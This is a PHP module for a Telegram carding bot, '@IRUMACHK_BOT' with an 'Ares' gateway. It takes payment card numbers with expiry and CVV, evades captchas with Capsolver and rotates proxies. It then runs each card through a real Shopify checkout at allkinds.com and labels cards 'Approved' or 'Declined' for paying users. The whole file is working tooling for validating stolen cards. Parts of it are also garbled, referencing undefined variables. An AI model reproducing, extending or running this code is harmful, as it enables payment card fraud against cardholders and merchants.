<?php
$message = $message ?? '';
list($cmd) = explode(" ", $message);
if($cmd == "/00" or $cmd == ".00" or $cmd == "!00"){  
    $NameGater ='Ares';
$gateway = "/ar $NameGater";

Contador($gateway);
is_credits();
deleteprm($userId);
Dcred($userId);
deltecred($userId);
is_gateroff($NameGater); //off Gater
deleteprm($userId); // delete Premium
Contador($gateway);

IS_BANNED($userId,$chatId,$message_id);
sendaction($chatId, typing);

deleteprm($userId);

$lista = substr($message, 4);

if(empty($lista)){
$lista = $r_msg;
}if(empty($lista)){
$lista = $q_msg;}

if(empty($lista)){
bot('sendMessage', [
                'chat_id' =>$chatId,
    'reply_to_message_id'=>$message_id,
    'parse_mode'=>'HTML',
                'text' =>"<b>$NameGater
Format: <code>cc|m|y|cvv</code></b>"
                ]);
        die();
}

$tiempo_inicial = microtime(true);

$card = json_encode(Parser1($lista));
$card = json_decode($card, true);
$cc = $card["card"];
$mes = $card["MES"];
$ano = $card["ANO"];
$cvv = $card["CVV"];
$valid = $card["valid"];


if($valid == "ERROR"){
reply_to($chatId,$message_id,$keyboard,"<b>Invalid format</b>");
die();
}

if(bannedbin(substr($cc, 0,6)) == true){
reply_to($chatId,$message_id,$keyboard,"<b>Bin Banned</b>.");
exit();
}

$userRankInfo = getUserRankAndInfo($userId, $username);
$Rank = $userRankInfo['rank'];
$displayUsername = $userRankInfo['username'];

AntiScript();
is_Antispma($userId, $chatId, $messageId, $keyboard);
    
    
$res = bininfo(substr($cc, 0,6));
$type = $res['type'] ?? 'Unknown';
$bank = $res['bank'] ?? 'Unknown';
$brand = $res['brand'] ?? 'Unknown';
$scheme = $res['level'] ?? 'Unknown';
$country = $res['country'] ?? 'Unknown';
$emoji = $res['Emoji'] ?? '🏳️';


$messageidtoedit1 = bot('sendMessage', [
    'chat_id' =>$chatId,
'reply_to_message_id'=>$message_id,
'parse_mode'=>'HTML',
    'text' =>"<b>ϟ CHECKING YOUR CARD
[ 🝂 WAIT A FEW SECONDS 🟥 ]
Gateway » $NameGater
CARD » <code>$cc|$mes|$ano|$cvv</code>
Time: <code>Processing...</code> | Gate: <code>$NameGater</code>
Checked by: <a href='tg://user?id=$userId'>$displayUsername</a> [<code>$Rank</code>]</b>"
]);

$messageidtoedit = capture(json_encode($messageidtoedit1), '"message_id":', ',');

antisppre($userId); //Premium
antispFree($userId); //Free User

$rotate = rotate();
$socks5 = socks5();

$solver = new \Capsolver\CapsolverClient(CAPSOLVER_API_KEY);

$curl = ShopifyIa('https://checkout-au.allkinds.com',"$cc|$mes|$ano|$cvv", $solver);
$resp = GetStr($curl, '<p class="notice__text">', '</p>');

$tiempo_final = microtime(true);
$tiempo = $tiempo_final - $tiempo_inicial;
$tiempo = substr($tiempo, 0, 4);
if(strlen($mes) == 1){
    $mes = '0'.$mes;
}
bot('editMessageText',[
    'chat_id'=>$chatId,
    'message_id'=>$messageidtoedit,
    'text'=>"<b>ϟ CHECKING YOUR CARD
[ ALMOST FINISHED 🟩 ]
Gateway » Ares
CARD » <code>$cc|$mes|$ano|$cvv</code>
Checked by: <a href='tg://user?id=$userId'>$displayUsername</a> [<code>$Rank</code>]</b>",
'parse_mode'=>'html',
'reply_to_message_id'=> $message_id]);
antisppre($gId);

$res_live = array(
'Address not Verified - Approved',
'Address not Verified - Insufficient Funds',
'Security codes does not match correct format (3-4 digits)',
'Transaction Normal - Insufficient Funds',
'Your order is confirmed'
);

if(in_array($resp,$res_live)){
$status = "Approved! 🟩";
$response = "$result2 🟩";
restarCredito($userId);
}elseif(substr_count($result, 'Thank you for your purchase!') or substr_count($result, 'You’ll receive a confirmation email with your order number shortly.') or substr_count($result, 'Thank you! -') or substr_count($result, 'You can find your order number in the receipt you received via email.')){
$status = "Approved! 🟩";
$response = "Your order is confirmed🟩";
restarCredito($userId);
}elseif(substr_count($curl, 'CVC Declined')){
$status = "Approved! 🟩";
$response = $resp;
restarCredito($userId);
}elseif(substr_count($curl, 'Not enough balance')){
$status = "Approved! 🟩";
$response = $resp;
restarCredito($userId);
}elseif(substr_count($curl, 'Uptade Shopify Dead')){
$status = "DECLINED 🔴";
$response = "Shopify Site Down";
}elseif(substr_count($curl, 'Shopify Fallando')){
$status = "DECLINED 🔴";
$response = "Shopify Error";
}elseif(substr_count($curl, 'No se encontró el producto')){
$status = "DECLINED 🔴";
$response = "Product Not Found";
}elseif(substr_count($curl, 'do_not_honor')){
$status = "DECLINED 🔴";
$response = "Do Not Honor";
}elseif(substr_count($curl, 'card_declined')){
$status = "DECLINED 🔴";
$response = "Card Declined";
}elseif(substr_count($curl, 'expired_card')){
$status = "DECLINED 🔴";
$response = "Expired Card";
}elseif(substr_count($curl, 'generic_decline')){
$status = "DECLINED 🔴";
$response = "Generic Decline";
}else{
$status = "[ DECLINED 🔴 ]";
$response = !empty($resp) && $resp != "null" ? $resp : "Unknown Error";
}
 
   
   
bot('editMessageText',[
    'chat_id'=>$chatId,
    'message_id'=>$messageidtoedit,
    'text'=>"<b>Card - 🝂 <code>$cc|$mes|$ano|$cvv</code> 
Status - 🝂 $status
Response - 🝂 $response 
Gateway - 🝂 $NameGater
──────────────────────
Bin - 🝂 <code>$brand</code> - <code>$scheme</code> - <code>$type</code> 
Bank - 🝂 <code>$bank </code> 
Country - 🝂 <code>$country </code>$emoji 
──────────────────────
Time in Progress - 🝂 $tiempo s
@IRUMACHK_BOT
Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[$Rank]</b>",
'parse_mode'=>'html',
'reply_to_message_id'=> $message_id]);


}
?>


